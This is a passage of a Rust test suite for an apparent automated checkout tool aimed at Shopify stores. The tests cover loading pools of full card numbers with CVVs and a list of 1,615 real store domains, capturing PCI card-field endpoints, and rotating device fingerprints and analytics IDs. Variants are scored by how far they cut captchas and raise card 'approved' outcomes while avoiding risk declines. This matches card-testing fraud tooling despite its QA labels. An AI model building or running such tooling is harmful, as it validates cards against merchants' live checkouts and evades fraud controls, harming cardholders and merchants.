            submit["variables"]["input"]["buyerIdentity"]["marketingConsent"][0]["email"]
                ["consentState"],
            json!("DECLINED")
        );
        assert_eq!(
            submit["variables"]["analytics"]["pageId"],
            json!(baseline_ctx.analytics_page_id)
        );

        let mut changed = FlowContext::default();
        changed.payload_options.include_approximate_postal_code = true;
        changed.payload_options.marketing_consent_state =
            Some(MarketingConsentState::PartiallyGranted);
        changed.payload_options.include_credit_card_bin = false;
        let changed_proposal = proposal_request_body(&changed, ProposalStage::Address);
        assert_eq!(
            changed_proposal["variables"]["includeApproximatePostalCode"],
            json!(true)
        );
        assert_eq!(
            changed_proposal["variables"]["buyerIdentity"]["marketingConsent"][0]["email"]
                ["consentState"],
            json!("PARTIALLY_GRANTED")
        );
        assert!(changed_proposal["variables"]["payment"]
            .get("creditCardBin")
            .is_none());
        let changed_shipping = proposal_request_body(&changed, ProposalStage::ShippingConfirm);
        assert!(changed_shipping["variables"]["payment"]
            .get("creditCardBin")
            .is_none());
        let changed_submit = submit_request_body(&changed);
        assert_eq!(
            changed_submit["variables"]["includeApproximatePostalCode"],
            json!(true)
        );
        assert_eq!(
            changed_submit["variables"]["input"]["buyerIdentity"]["marketingConsent"][0]["email"]
                ["consentState"],
            json!("PARTIALLY_GRANTED")
        );
        assert!(changed_submit["variables"]["input"]["payment"]
            .get("creditCardBin")
            .is_none());

        let mut rotated_ctx = FlowContext::default();
        let rotate_fp =
            ExperimentVariant::rotate_fingerprint_id("rotate_fp", "rotate fingerprint per run");
        let validation = apply_variant_to_context(&mut rotated_ctx, &rotate_fp, 42).expect("valid");
        assert!(validation.is_valid());
        assert_ne!(rotated_ctx.fingerprint_id, baseline_ctx.fingerprint_id);
        assert_eq!(rotated_ctx.fingerprint_id, make_run_uuid(42, "fingerprint"));
        assert_ne!(
            make_run_uuid(42, "fingerprint"),
            make_run_uuid(43, "fingerprint")
        );
        assert_eq!(make_run_uuid(42, "fingerprint").len(), 36);
        assert_eq!(
            rotated_ctx.analytics_page_id,
            baseline_ctx.analytics_page_id
        );
        let rotated_body = proposal_request_body(&rotated_ctx, ProposalStage::Initial);
        assert_eq!(
            rotated_body["variables"]["note"]["customAttributes"][0]["value"],
            json!(rotated_ctx.fingerprint_id)
        );
        assert_eq!(
            rotated_body["variables"]["includeApproximatePostalCode"],
            json!(false)
        );

        let rotate_page = ExperimentVariant::rotate_analytics_page_id(
            "rotate_page",
            "rotate analytics pageId per run",
        );
        apply_variant_to_context(&mut rotated_ctx, &rotate_page, 43).expect("valid");
        assert_ne!(
            rotated_ctx.analytics_page_id,
            baseline_ctx.analytics_page_id
        );
        let rotated_submit = submit_request_body(&rotated_ctx);
        assert_eq!(
            rotated_submit["variables"]["analytics"]["pageId"],
            json!(rotated_ctx.analytics_page_id)
        );
        assert_eq!(
            rotated_submit["variables"]["input"]["payment"]["creditCardBin"],
            json!(rotated_ctx.card_bin)
        );
    }

    #[test]
    fn variant_validation_flags_overconditioning_and_rejects_invalid_shapes() {
        let baseline = ExperimentVariant::baseline();
        let validation = baseline.validate();
        assert!(validation.is_valid());
        assert_eq!(validation.condition_count, 0);
        assert!(!validation.is_overconditioned());
        assert!(baseline.active_condition_keys().is_empty());

        let single = ExperimentVariant::with_profile(
            "safari_swap",
            "one coherent profile swap",
            DeviceProfile::safari_macos_18(),
        );
        let single_validation = single.validate();
        assert!(single_validation.is_valid());
        assert_eq!(single_validation.condition_count, 1);
        assert!(!single_validation.is_overconditioned());
        assert_eq!(single.active_condition_keys().len(), 1);
        assert!(single.active_condition_keys()[0].contains("safari_18_macos"));

        let two = ExperimentVariant::new(
            "two_conditions",
            VariantKind::Payload,
            "two payload changes",
            vec![
                TinyChange::include_approximate_postal_code(true, "include approximate postcode"),
                TinyChange::rotate_analytics_page_id("rotate page id"),
            ],
        );
        let two_validation = two.validate();
        assert!(two_validation.is_valid());
        assert_eq!(two_validation.condition_count, 2);
        assert!(two_validation.is_overconditioned());
        assert!(two_validation
            .warnings
            .iter()
            .any(|warning| warning.contains("overconditioned")));

        let three = ExperimentVariant::new(
            "three_conditions",
            VariantKind::Payload,
            "too many changes",
            vec![
                TinyChange::include_approximate_postal_code(true, "include approximate postcode"),
                TinyChange::rotate_analytics_page_id("rotate page id"),
                TinyChange::marketing_consent_state(
                    MarketingConsentState::PartiallyGranted,
                    "consent state",
                ),
            ],
        );
        assert!(!three.validate().is_valid());
        assert!(three
            .validate()
            .errors
            .iter()
            .any(|error| error.contains("hard cap")));

        let control_with_changes = ExperimentVariant::new(
            "bad_control",
            VariantKind::Control,
            "control with changes",
            vec![TinyChange::rotate_fingerprint_id("rotate")],
        );
        assert!(!control_with_changes.validate().is_valid());

        let empty_payload =
            ExperimentVariant::new("bad_empty", VariantKind::Payload, "no changes", Vec::new());
        assert!(!empty_payload.validate().is_valid());

        let duplicate = ExperimentVariant::new(
            "bad_duplicate",
            VariantKind::Payload,
            "duplicate changes",
            vec![
                TinyChange::rotate_analytics_page_id("rotate page"),
                TinyChange::rotate_analytics_page_id("rotate page"),
            ],
        );
        assert!(!duplicate.validate().is_valid());

        let kind_mismatch = ExperimentVariant::new(
            "bad_kind",
            VariantKind::Payload,
            "wrong kind",
            vec![TinyChange::rotate_fingerprint_id("rotate fingerprint")],
        );
        assert!(!kind_mismatch.validate().is_valid());

        let mut incoherent = DeviceProfile::baseline();
        incoherent.browser_family = BrowserFamily::Safari;
        incoherent.user_agent = DeviceProfile::safari_macos_18().user_agent;
        let bad_profile = ExperimentVariant::with_profile("bad_profile", "invalid", incoherent);
        assert!(!bad_profile.validate().is_valid());

        let mut ctx = FlowContext::default();
        let before_fp = ctx.fingerprint_id.clone();
        apply_variant_to_context(&mut ctx, &baseline, 7).expect("baseline");
        assert_eq!(ctx.fingerprint_id, before_fp);
        assert_eq!(ctx.device_profile.id, DeviceProfile::baseline().id);
        assert!(ctx.payload_options == PayloadOptions::default());
        assert!(apply_variant_to_context(&mut ctx, &three, 7).is_err());
    }

    fn make_luhn_valid(prefix: &str) -> String {
        for check in 0..10 {
            let candidate = format!("{prefix}{check}");
            if luhn_valid(&candidate) {
                return candidate;
            }
        }
        unreachable!("luhn check digit exists")
    }

    #[test]
    fn card_secret_redacts_and_card_pool_reports_safely() {
        let pan = make_luhn_valid(&"9".repeat(15));
        let mut bad_chars: Vec<char> = pan.chars().collect();
        let last_index = bad_chars.len() - 1;
        let next_digit = (bad_chars[last_index].to_digit(10).unwrap() + 1) % 10;
        bad_chars[last_index] = char::from_digit(next_digit, 10).unwrap();
        let bad_pan: String = bad_chars.into_iter().collect();
        let cvv = format!("{:03}", 2 * 3 * 43);
        assert!(luhn_valid(&pan));
        assert!(!luhn_valid(&bad_pan));

        let card = CardSecret::new(&pan, "12", "30", &cvv).expect("valid card");
        assert_eq!(card.bin(), &pan[..6]);
        assert_eq!(card.last4(), &pan[pan.len() - 4..]);
        assert_eq!(card.expiry_month(), "12");
        assert_eq!(card.expiry_year(), "30");
        assert_eq!(card.fingerprint_hash(), card.redacted().fingerprint_hash);
        assert_eq!(
            card.fingerprint_hash(),
            CardSecret::new(&pan, "12", "30", &cvv)
                .unwrap()
                .fingerprint_hash()
        );

        let debug = format!("{card:?}");
        let display = format!("{card}");
        let redacted_debug = format!("{:?}", card.redacted());
        for rendered in [&debug, &display, &redacted_debug] {
            assert!(
                !rendered.contains(&pan),
                "card secret leaked PAN: {rendered}"
            );
            assert!(
                !rendered.contains(&cvv),
                "card secret leaked CVV: {rendered}"
            );
        }
        assert!(debug.contains(card.bin()));
        assert!(debug.contains(card.last4()));
        let input = card.to_card_input("QA Tester");
        assert_eq!(input.number, pan);
        assert_eq!(input.verification_value, cvv);
        assert_eq!(input.name, "QA Tester");

        let bad_shape_line = format!("{pan}|13|30|{cvv}");
        let error = CardSecret::parse_line(&bad_shape_line)
            .expect_err("invalid month must fail")
            .to_string();
        assert!(!error.contains(&pan));
        assert!(!error.contains(&cvv));
        assert!(CardSecret::parse_line("not-a-card").is_err());

        let pool_text =
            format!("{pan}|12|30|{cvv}\n{bad_pan}|01|29|{cvv}\nnot-a-card\n\n{pan}|12|30|{cvv}\n");
        let pool = CardPool::from_text(&pool_text);
        assert_eq!(pool.len(), 2);
        assert_eq!(pool.report().total_lines, 5);
        assert_eq!(pool.report().blank_lines, 1);
        assert_eq!(pool.report().valid_format, 3);
        assert_eq!(pool.report().invalid_shape, 1);
        assert_eq!(pool.report().luhn_failures, 1);
        assert_eq!(pool.report().duplicates_skipped, 1);
        assert_eq!(pool.report().loaded, 2);
        assert_eq!(pool.card_for_run(2).unwrap().last4(), card.last4());
        let pool_debug = format!("{pool:?}");
        let pool_display = format!("{pool}");
        for rendered in [&pool_debug, &pool_display] {
            assert!(!rendered.contains(&pan));
            assert!(!rendered.contains(&bad_pan));
            assert!(!rendered.contains(&cvv));
        }
    }

    #[test]
    fn address_pool_loads_synthetic_json_and_applies_uk_qa() {
        let json = r#"[{"address1":"1 QA Test Ave","address2":"","city":"Denver","province":"CO","zip":"80213","country":"US","phone":"3030000000"}]"#;
        let pool = AddressPool::parse_json(json).expect("address json");
        assert_eq!(pool.len(), 1);
        let mut ctx = FlowContext::default();
        pool.apply_to_context(0, &mut ctx).expect("apply address");
        assert_eq!(ctx.address1, "1 QA Test Ave");
        assert_eq!(ctx.country_code, "US");
        assert_eq!(ctx.zone_code, "CO");
        assert_eq!(ctx.currency, "USD");
        assert_eq!(ctx.email, SYNTHETIC_QA_EMAIL);

        let mut uk_ctx = FlowContext::default();
        let applied = AddressPool::apply_synthetic_uk_qa(&mut uk_ctx);
        assert_eq!(applied.country, "GB");
        assert_eq!(uk_ctx.country_code, "GB");
        assert_eq!(uk_ctx.zone_code, "ENG");
        assert_eq!(uk_ctx.currency, "GBP");
        assert_eq!(uk_ctx.email, SYNTHETIC_QA_EMAIL);
        assert_eq!(uk_ctx.phone, "7700900123");
        assert_eq!(uk_ctx.phone_country_code, "GB");
        assert_eq!(uk_ctx.first_name, SYNTHETIC_QA_FIRST_NAME);
        assert_eq!(uk_ctx.last_name, SYNTHETIC_QA_LAST_NAME);
    }

    #[test]
    fn run_log_append_load_ignores_malformed_and_blocks_invalid() {
        let path = temp_log_path("append");
        let run1 = sample_run("baseline", &[], RunOutcome::CaptchaRequired, true, 0.8);
        let run2 = sample_run(
            "rotate_fp",
            &["fingerprint:rotate_fingerprint_id"],
            RunOutcome::ApprovedOnly,
            false,
            0.9,
        );
        append_run_record(&path, &run1).expect("append run1");
        append_experiment_run(&path, &run2).expect("append run2");

        {
            let mut file = OpenOptions::new()
                .append(true)
                .open(&path)
                .expect("open log");
            file.write_all(b"{not-json}\n\n{\"run_id\":\"x\"}\n")
                .expect("append malformed");
        }
        let loaded = load_run_log(&path).expect("load log");
        assert_eq!(loaded.runs.len(), 2);
        assert_eq!(loaded.malformed_lines, 2);
        assert_eq!(loaded.blank_lines, 1);
        assert_eq!(loaded.total_lines, 5);
        assert_eq!(loaded.runs[0].variant_id, "baseline");
        assert_eq!(loaded.runs[1].outcome, RunOutcome::ApprovedOnly);
        assert_eq!(loaded.runs[1].active_conditions.len(), 1);
        let text = std::fs::read_to_string(&path).expect("read log");
        assert!(text.contains("\"card_last4\":\"0000\""));
        assert!(text.contains("\"captcha_observed\":true"));
        assert!(text.contains("\"step_completion_ratio\":0.9"));
        assert!(!text.contains("verification_value"));
        let loaded_runs = load_runs(&path).expect("load_runs");
        assert_eq!(loaded_runs.len(), 2);
        assert_eq!(loaded_runs[0].success_ratio, 0.0);
        assert_eq!(loaded_runs[1].success_ratio, 1.0);
        assert_eq!(loaded_runs[1].step_completion_ratio, 0.9);

        let missing = temp_log_path("missing_log");
        let empty = load_run_log(&missing).expect("missing log is empty");
        assert!(empty.runs.is_empty());
        assert_eq!(empty.total_lines, 0);
        assert_eq!(empty.malformed_lines, 0);

        let mut invalid_run = run1.clone();
        invalid_run.run_id.clear();
        assert!(append_run_record(&path, &invalid_run).is_err());
        let _ = std::fs::remove_file(&path);
    }

    #[test]
    fn scoring_captcha_reduction_and_higher_success_raise_score() {
        let mut runs = Vec::new();
        for index in 0..5 {
            let mut run = sample_run("baseline", &[], RunOutcome::CaptchaRequired, true, 0.6);
            run.run_id = format!("base-{index}");
            runs.push(run);
        }
        for index in 0..5 {
            let mut run = sample_run(
                "no_captcha",
                &["fingerprint:rotate_fingerprint_id"],
                RunOutcome::ApprovedOnly,
                false,
                0.6,
            );
            run.run_id = format!("nocap-{index}");
            runs.push(run);
        }
        let baseline_score = score_runs(&runs, "baseline");
        assert_eq!(baseline_score.score, 0.0);
        assert_eq!(baseline_score.recommendation, Recommendation::Neutral);
        assert_eq!(baseline_score.captcha_observed_runs, 5);
        let reduced = score_runs(&runs, "no_captcha");
        assert!(reduced.score > baseline_score.score);
        assert_eq!(reduced.captcha_observed_runs, 5);
        assert!(reduced.captcha_rate < baseline_score.captcha_rate);
        assert!(reduced.smoothed_captcha_rate < baseline_score.smoothed_captcha_rate);
        assert!(reduced.confidence > 0.0 && reduced.confidence < 1.0);
        assert!(reduced.rationale.contains("captcha"));
        assert!(reduced.rationale.contains("observed"));
        assert_eq!(reduced.recommendation, Recommendation::Promote);

        // Higher outcome success raises score even when step completion is
        // lower than baseline (step completion is diagnostic only).
        let mut success_runs = Vec::new();
        for index in 0..5 {
            let mut base = sample_run("baseline", &[], RunOutcome::Error, false, 0.9);
            base.run_id = format!("sbase-{index}");
            base.captcha_observed = true;
            base.captcha_required = false;
            success_runs.push(base);
            let mut high = sample_run("higher_success", &[], RunOutcome::ApprovedOnly, false, 0.1);
            high.run_id = format!("high-{index}");
            success_runs.push(high);
        }
        let base = score_runs(&success_runs, "baseline");
        let high = score_runs(&success_runs, "higher_success");
        assert!(high.score > base.score);
        assert!(high.score > 0.0);
        assert!(high.success_quality > base.success_quality);
        assert!(high.avg_step_completion_ratio < base.avg_step_completion_ratio);
        assert_eq!(high.approval_rate, 1.0);
        assert_eq!(base.approval_rate, 0.0);
    }

    #[test]
    fn scoring_unobserved_captcha_uses_prior_not_zero() {
        let mut runs = Vec::new();
        for index in 0..5 {
            let mut base = sample_run("baseline", &[], RunOutcome::Error, false, 0.8);
            base.run_id = format!("ubase-{index}");
            assert!(!base.captcha_observed);
            runs.push(base);
            let mut unobserved = sample_run("unobserved", &[], RunOutcome::Error, false, 0.9);
            unobserved.run_id = format!("unobs-{index}");
            assert!(!unobserved.captcha_observed);
            runs.push(unobserved);
        }
        let base = score_runs(&runs, "baseline");
        let variant = score_runs(&runs, "unobserved");
        assert_eq!(base.captcha_observed_runs, 0);
        assert_eq!(variant.captcha_observed_runs, 0);
        assert_eq!(base.smoothed_captcha_rate, 0.5);
        assert_eq!(variant.smoothed_captcha_rate, 0.5);
        assert_eq!(variant.score, base.score);
        assert!(variant.rationale.contains("unobserved"));
        assert!(variant.rationale.contains("prior 0.500"));
        assert!(!variant.rationale.contains("captcha 0.0%"));
        let display = format!("{variant}");
        assert!(display.contains("unobserved"));
        assert!(!display.contains("captcha=0.0%"));
    }

    #[test]
    fn scoring_observed_captcha_required_lowers_score() {
        let mut runs = Vec::new();
        for index in 0..5 {
            let mut base = sample_run("baseline", &[], RunOutcome::ApprovedOnly, false, 0.5);
            base.run_id = format!("cbase-{index}");
            runs.push(base);
            let mut captcha = sample_run(
                "observed_captcha",
                &["fingerprint:rotate_fingerprint_id"],
                RunOutcome::CaptchaRequired,
                true,
                0.9,
            );
            captcha.run_id = format!("captcha-{index}");
            runs.push(captcha);
        }
        let base = score_runs(&runs, "baseline");
        let captcha = score_runs(&runs, "observed_captcha");
        assert_eq!(base.captcha_observed_runs, 5);
        assert_eq!(captcha.captcha_observed_runs, 5);
        assert_eq!(captcha.captcha_required_count, 5);
        assert_eq!(captcha.captcha_rate, 1.0);
        assert!(captcha.smoothed_captcha_rate > base.smoothed_captcha_rate);
        assert!(captcha.score < base.score);
        assert!(captcha.score < 0.0);
        assert_eq!(captcha.recommendation, Recommendation::Reject);
        assert!(captcha
            .rationale
            .contains("captcha 100.0% over 5 observed run(s)"));
    }

    #[test]
    fn scoring_outcome_success_separates_from_step_completion() {
        assert_eq!(RunOutcome::Charged.success_value(), 1.0);
        assert_eq!(RunOutcome::ApprovedOnly.success_value(), 1.0);
        assert_eq!(RunOutcome::CaptchaRequired.success_value(), 0.0);
        assert_eq!(RunOutcome::Declined.success_value(), 0.0);
        assert_eq!(RunOutcome::Error.success_value(), 0.0);
        assert_eq!(RunOutcome::Timeout.success_value(), 0.0);
        assert_eq!(RunOutcome::Unknown.success_value(), 0.0);

        let mut runs = Vec::new();
        for index in 0..5 {
            let mut base = sample_run("baseline", &[], RunOutcome::ApprovedOnly, false, 0.2);
            base.run_id = format!("sbase-{index}");
            runs.push(base);
            let mut same_success_low_steps = sample_run(
                "same_success_low_steps",
                &[],
                RunOutcome::ApprovedOnly,
                false,
                0.05,
            );
            same_success_low_steps.run_id = format!("lows-{index}");
            runs.push(same_success_low_steps);
            let mut failure_high_steps =
                sample_run("failure_high_steps", &[], RunOutcome::Error, false, 1.0);
            failure_high_steps.run_id = format!("highs-{index}");
            failure_high_steps.captcha_observed = true;
            runs.push(failure_high_steps);
        }
        let base = score_runs(&runs, "baseline");
        let same = score_runs(&runs, "same_success_low_steps");
        let failure = score_runs(&runs, "failure_high_steps");
        assert_eq!(same.score, base.score);
        assert_eq!(same.success_quality, base.success_quality);
        assert!(same.avg_step_completion_ratio < base.avg_step_completion_ratio);
        assert!(failure.score < base.score);
        assert!(failure.success_quality < base.success_quality);
        assert!(failure.avg_step_completion_ratio > base.avg_step_completion_ratio);
        assert!(failure.rationale.contains("step_completion"));
    }

    #[test]
    fn run_log_parses_legacy_records_backward_compatibly() {
        let path = temp_log_path("legacy");
        let legacy_line =
            |outcome: &str, captcha_required: bool, success_ratio: f64, steps: &[&str]| -> String {
                json!({
                    "run_id": format!("legacy-{outcome}"),
                    "timestamp": "2026-12-19T00:00:00Z",
                    "variant_id": "legacy_variant",
                    "active_conditions": ["fingerprint:rotate_fingerprint_id"],
                    "profile_id": "baseline_chrome_159_windows",
                    "card_bin": "000000",
                    "card_last4": "0000",
                    "card_fingerprint_hash": "0000000000000000",
                    "card_exp_month": "12",
                    "card_exp_year": "30",
                    "site": "https://minky.com",
                    "outcome": outcome,
                    "captcha_required": captcha_required,
                    "captcha_reduced": null,
                    "proxy_outcome": "direct",
                    "requests_made": 5,
                    "steps_completed": steps,
                    "success_ratio": success_ratio,
                    "risk_flags": [],
                    "notes": "legacy record without new optional fields",
                })
                .to_string()
            };
        let lines = [
            legacy_line("ERROR", false, 0.8333, &["cart_add", "pci_tokenize"]),
            legacy_line("DECLINED", false, 0.5, &["cart_add", "poll"]),
            legacy_line("CAPTCHA_REQUIRED", true, 0.25, &["cart_add"]),
            legacy_line("APPROVED_ONLY", false, 0.75, &["cart_add"]),
            json!({
                "run_id": "explicit-1",
                "timestamp": "2026-12-19T00:00:01Z",
                "variant_id": "legacy_variant",
                "active_conditions": [],
                "profile_id": "baseline_chrome_159_windows",
                "card_bin": "000000",
                "card_last4": "0000",
                "card_fingerprint_hash": "0000000000000000",
                "card_exp_month": "12",
                "card_exp_year": "30",
                "site": "https://minky.com",
                "outcome": "ERROR",
                "captcha_observed": false,
                "captcha_required": false,
                "captcha_reduced": null,
                "proxy_outcome": "direct",
                "requests_made": 1,
                "steps_completed": ["cart_add"],
                "step_completion_ratio": 0.4,
                "success_ratio": 0.99,
                "risk_flags": [],
                "notes": "explicit new fields",
            })
            .to_string(),
        ];
        std::fs::write(&path, format!("{}\n", lines.join("\n"))).expect("write legacy log");
        let loaded = load_run_log(&path).expect("load legacy");
        assert_eq!(loaded.runs.len(), 5);
        assert_eq!(loaded.malformed_lines, 0);

        let error_run = &loaded.runs[0];
        assert_eq!(error_run.outcome, RunOutcome::Error);
        assert!(!error_run.captcha_observed);
        assert_eq!(error_run.success_ratio, 0.0);
        assert!((error_run.step_completion_ratio - 0.8333).abs() < 1e-9);

        let declined_poll = &loaded.runs[1];
        assert_eq!(declined_poll.outcome, RunOutcome::Declined);
        assert!(declined_poll.captcha_observed);
        assert_eq!(declined_poll.success_ratio, 0.0);
        assert_eq!(declined_poll.step_completion_ratio, 0.5);

        let captcha = &loaded.runs[2];
        assert_eq!(captcha.outcome, RunOutcome::CaptchaRequired);
        assert!(captcha.captcha_observed);
        assert_eq!(captcha.success_ratio, 0.0);
        assert_eq!(captcha.step_completion_ratio, 0.25);

        let approved = &loaded.runs[3];
        assert_eq!(approved.outcome, RunOutcome::ApprovedOnly);
        assert!(approved.captcha_observed);
        assert_eq!(approved.success_ratio, 1.0);
        assert_eq!(approved.step_completion_ratio, 0.75);

        let explicit = &loaded.runs[4];
        assert_eq!(explicit.outcome, RunOutcome::Error);
        assert!(!explicit.captcha_observed);
        assert_eq!(explicit.success_ratio, 0.0);
        assert_eq!(explicit.step_completion_ratio, 0.4);
        let _ = std::fs::remove_file(&path);
    }

    #[test]
    fn checkout_html_capture_extracts_pci_build_from_card_fields_url() {
        let mut session = DynamicSession::new_default().expect("client");
        session.capture_checkout_html(
            r#"<script src="https://checkout.pci.shopifyinc.com/build/abc1234/card_fields.js"></script><script>var x=1;</script>"#,
        );
        assert!(session.captured_fields().hosted_fields_url.is_none());
        assert_eq!(
            session.captured_fields().card_fields_url.as_deref(),
            Some("https://checkout.pci.shopifyinc.com/build/abc1234/card_fields.js")
        );
        assert_eq!(session.ctx().pci_host, "checkout.pci.shopifyinc.com");
        assert_eq!(session.ctx().pci_build_segment, "abc1234");
        assert_eq!(
            session.ctx().pci_base_url(),
            "https://checkout.pci.shopifyinc.com/build/abc1234"
        );
        assert_eq!(
            session.captured_fields().pci_sessions_url.as_deref(),
            Some("https://checkout.pci.shopifyinc.com/sessions")
        );

        let mut relative = DynamicSession::new_default().expect("client");
        relative.capture_checkout_html(r#"<script src="/build/def5678/card_fields.js"></script>"#);
        assert!(relative.captured_fields().hosted_fields_url.is_none());
        assert_eq!(
            relative.captured_fields().card_fields_url.as_deref(),
            Some("/build/def5678/card_fields.js")
        );
        assert_eq!(relative.ctx().pci_build_segment, "def5678");
        assert_eq!(
            relative.captured_fields().pci_sessions_url.as_deref(),
            Some("https://checkout.pci.shopifyinc.com/sessions")
        );
    }

    #[test]
    fn scoring_penalizes_multi_condition_and_risk_decline_variants() {
        let mut runs = Vec::new();
        for index in 0..5 {
            let mut run = sample_run("baseline", &[], RunOutcome::CaptchaRequired, true, 0.8);
            run.run_id = format!("mb-{index}");
            runs.push(run);
            let mut one = sample_run(
                "one_condition",
                &["fingerprint:rotate_fingerprint_id"],
                RunOutcome::ApprovedOnly,
                false,
                0.9,
            );
            one.run_id = format!("m1-{index}");
            runs.push(one);
            let mut two = sample_run(
                "two_conditions",
                &[
                    "fingerprint:rotate_fingerprint_id",
                    "payload:rotate_analytics_page_id",
                ],
                RunOutcome::ApprovedOnly,
                false,
                0.9,
            );
            two.run_id = format!("m2-{index}");
            runs.push(two);
            let mut risky = sample_run(
                "risky_condition",
                &["fingerprint:rotate_fingerprint_id"],
                RunOutcome::ApprovedOnly,
                false,
                0.9,
            );
            risky.run_id = format!("risk-{index}");
            if index == 0 {
                risky.outcome = RunOutcome::Declined;
                risky.risk_flags.push("RISK_DECLINE".to_string());
            }
            runs.push(risky);
        }
        let one = score_runs(&runs, "one_condition");
        let two = score_runs(&runs, "two_conditions");
        let risky = score_runs(&runs, "risky_condition");
        assert!(two.score < one.score);
        assert!(two.overconditioned);
        assert!(two.condition_penalty > 0.0);
        assert!(one.score - two.score >= 11.0);
        assert_ne!(two.recommendation, Recommendation::Promote);
        assert!(two.rationale.contains("overconditioned"));
        assert!(risky.risk_declines >= 1);
        assert!(risky.risk_penalty > 0.0);
        assert!(risky.score < one.score);
    }

    #[test]
    fn scoring_small_sample_is_inconclusive_and_missing_log_handled() {
        let mut runs = Vec::new();
        for index in 0..5 {
            let mut run = sample_run("baseline", &[], RunOutcome::CaptchaRequired, true, 0.8);
            run.run_id = format!("sb-{index}");
            runs.push(run);
        }
        let mut single = sample_run(
            "one_run_variant",
            &["fingerprint:rotate_fingerprint_id"],
            RunOutcome::ApprovedOnly,
            false,
            1.0,
        );
        single.run_id = "single-0".to_string();
        runs.push(single);
        let score = score_runs(&runs, "one_run_variant");
        assert_eq!(score.runs, 1);
        assert_eq!(score.recommendation, Recommendation::Inconclusive);
        assert!(score.confidence < 0.5);
        assert!(score.rationale.contains("sample too small"));
        assert!(score.score.abs() < 100.0);

        let missing = score_runs(&runs, "does_not_exist");
        assert_eq!(missing.runs, 0);
        assert_eq!(missing.recommendation, Recommendation::Inconclusive);

        let path = temp_log_path("score_funcs");
        for run in &runs {
            append_run_record(&path, run).expect("append");
        }
        {
            let mut file = OpenOptions::new().append(true).open(&path).expect("open");
            file.write_all(b"malformed-line\n")
                .expect("append malformed");
        }
        let single_score = score_variant(&path, "one_run_variant").expect("score variant");
        assert_eq!(single_score.runs, 1);
        assert_eq!(single_score.recommendation, Recommendation::Inconclusive);
        let all_scores = score_all_variants(&path).expect("score all");
        assert_eq!(all_scores.len(), 2);
        let baseline = all_scores
            .iter()
            .find(|score| score.variant_id == "baseline")
            .expect("baseline score");
        assert_eq!(baseline.runs, 5);
        let invalid = score_variant(&path, "single_change").expect("absent variant");
        assert_eq!(invalid.runs, 0);
        assert_eq!(invalid.recommendation, Recommendation::Inconclusive);
        let _ = std::fs::remove_file(&path);

        let missing_path = temp_log_path("score_missing");
        let missing_score = score_variant(&missing_path, "baseline").expect("missing log");
        assert_eq!(missing_score.runs, 0);
        assert_eq!(missing_score.recommendation, Recommendation::Inconclusive);
        assert!(score_all_variants(&missing_path)
            .expect("missing score all")
            .is_empty());
    }

    #[test]
    fn site_pool_loads_dedupes_round_robin_and_displays_safely() {
        let text = "\u{feff}# comment\n\nExample.COM\nhttps://example.com/\nhttp://insecure.example\nftp://files.example\nhttps://shop.example/path?token=secret-query\nshop.example\nnot a host\n";
        let mut pool = SitePool::from_text(text);
        assert_eq!(
            pool.sites(),
            &[
                "https://example.com".to_string(),
                "https://shop.example".to_string()
            ]
        );
        let report = pool.report();
        assert_eq!(report.total_lines, 9);
        assert_eq!(report.blank_lines, 1);
        assert_eq!(report.comment_lines, 1);
        assert_eq!(report.invalid_lines, 3);
        assert_eq!(report.duplicates_skipped, 2);
        assert_eq!(report.loaded, 2);

        assert_eq!(pool.site_at(0), Some("https://example.com"));
        assert_eq!(pool.site_at(1), Some("https://shop.example"));
        assert_eq!(pool.site_at(2), Some("https://example.com"));
        assert_eq!(pool.site_at(5), Some("https://shop.example"));
        assert_eq!(pool.next_site(), Some("https://example.com"));
        assert_eq!(pool.next_site(), Some("https://shop.example"));
        assert_eq!(pool.cursor(), 0);
        assert_eq!(pool.next_site(), Some("https://example.com"));
        pool.reset_cursor();
        assert_eq!(pool.next_site(), Some("https://example.com"));

        let rendered = format!("{pool} {:?} {}", pool.to_json(), pool);
        assert!(rendered.contains("loaded=2"));
        assert!(!rendered.contains("secret-query"));

        let mut empty = SitePool::from_text("# only comments\n\n");
        assert!(empty.is_empty());
        assert_eq!(empty.next_site(), None);
        assert_eq!(empty.site_at(0), None);

        let path = temp_log_path("sites");
        std::fs::write(
            &path,
            "a.example.com\nhttps://b.example.com/\na.example.com\n",
        )
        .expect("write site file");
        let loaded = SitePool::load_from_file(&path).expect("load site file");
        assert_eq!(
            loaded.sites(),
            &[
                "https://a.example.com".to_string(),
                "https://b.example.com".to_string()
            ]
        );
        let _ = std::fs::remove_file(&path);
    }

    fn site_temp_path(tag: &str, suffix: &str) -> std::path::PathBuf {
        static NEXT: AtomicU64 = AtomicU64::new(0);
        let counter = NEXT.fetch_add(1, Ordering::Relaxed);
        let nanos = SystemTime::now()
            .duration_since(UNIX_EPOCH)
            .map(|duration| duration.as_nanos())
            .unwrap_or(0);
        std::env::temp_dir().join(format!(
            "rust_sh_go_sites_test_{tag}_{pid}_{nanos}_{counter}{suffix}",
            pid = std::process::id()
        ))
    }

    fn rust_sites_txt_path() -> std::path::PathBuf {
        let candidates = [
            std::path::PathBuf::from("rust-sh/sites.txt"),
            std::path::PathBuf::from(env!("CARGO_MANIFEST_DIR")).join("rust-sh/sites.txt"),
            std::path::PathBuf::from("sites.txt"),
        ];
        for candidate in candidates {
            if candidate.is_file() {
                return candidate;
            }
        }
        panic!("rust-sh/sites.txt not found for offline site pool test");
    }

    fn site_test_info(url: &str, price: f64, price_known: bool) -> SiteInfo {
        SiteInfo {
            url: url.to_string(),
            variant_id: String::new(),
            price,
            price_known,
        }
    }

    #[test]
    fn rust_sites_txt_and_convenience_loader_match_go_plain_list_parity() {
        let path = rust_sites_txt_path();
        let pool = load_site_info_txt(&path).expect("load rust-sh/sites.txt");
        assert_eq!(pool.len(), 1615);
        for (key, info) in &pool {
            assert!(key.starts_with("https://"), "unexpected key: {key}");
            assert_eq!(&info.url, key);
            assert!(info.variant_id.is_empty());
            assert!(!info.price_known);
            assert_eq!(info.price, SITE_PRICE_UNKNOWN);
            assert_eq!(info.price, 999999.0);
        }
        assert!(pool.contains_key("https://034c76-74-2.myshopify.com"));

        let startup = load_rust_site_pool();
        assert_eq!(startup.len(), 1615);
        assert!(startup.contains_key("https://zulay-kitchen-clearwater.myshopify.com"));

        let missing = site_temp_path("missing_sites", ".txt");
        assert!(load_site_info_txt(&missing).is_none());
        let empty_pool = load_site_pool_from_paths(
            site_temp_path("missing_json", ".json"),
            &missing,
            site_temp_path("missing_deny", ".txt"),
        );
        assert!(empty_pool.is_empty());
    }

    #[test]
    fn site_json_loader_parses_normalizes_dedupes_and_skips_invalid_entries() {
        let path = site_temp_path("sites_json", ".json");
        let body = r#"[
